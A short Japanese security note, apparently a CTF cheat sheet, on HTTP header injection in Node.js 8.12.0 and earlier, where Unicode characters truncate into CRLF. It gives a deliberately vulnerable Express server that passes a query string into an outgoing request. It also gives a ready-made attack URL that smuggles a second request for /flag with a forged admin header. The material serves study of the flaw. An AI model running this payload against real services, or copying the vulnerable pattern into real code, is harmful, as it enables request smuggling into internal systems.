# HTTPヘッダインジェクション/HTTP response header injection

Unicode文字列でのCRLFインジェクション

`%C4%A0` がスペース
`%C4%8D%C4%8A` が改行

## 脆弱なソースコード (modejs 8.12.0以下)

```
//node 8.12.0
var express = require('express');
var app = express();
var fs = require('fs');
var path = require('path');
var http = require('http');

app.get('/', function(req, res) {
    var q = req.query.q;
    var resp = "";
    if (q) {
        //ここに接続先を設定
        var url = 'http://192.168.5.33:4444/?' + q
        console.log(url)
        try {
            http.get(url, function(resp) {
                resp.setEncoding('utf8');
                resp.on('error', function(err) {
                    if (err.code === "ECONNRESET") {
                        console.log("Timeout occurs");
                        return;
                    }
                });
                resp.on('data', function(chunk) {
                    resps = chunk.toString();
                    res.send(resps);
                }).on('error', (e) => {
                    res.send(e.message);});
            });
        } catch (error) {
            console.log(error);
        }
    }

})

var server = app.listen(6003, function() {
    var host = server.address().address
    var port = server.address().port
    console.log("Example app listening at http://%s:%s", host, port)
})

```

## 攻撃方法

`http://localhost:6003/core?q=%C4%A0HTTP%2F1.1%C4%8D%C4%8AHost%3A%C4%A0127.0.0.1%C4%8D%C4%8A%C4%8D%C4%8AGET%C4%A0%2Fflag%C4%A0HTTP%2F1.1%C4%8D%C4%8AHost%3A%C4%A0127.0.0.1%C4%8D%C4%8Aadminauth%3A%C4%A0secretpassword%C4%8D%C4%8Apug%3A%C4%A0aaa%C4%8D%C4%8Adummy%3A%C4%A0`

で

```
GET /? HTTP/1.1
Host: 127.0.0.1

GET /flag HTTP/1.1
Host: 127.0.0.1
adminauth: secretpassword
pug: aaa
```

みたいなヘッダが送信される

## 参考

https://r3billions.com/writeup-split-second/
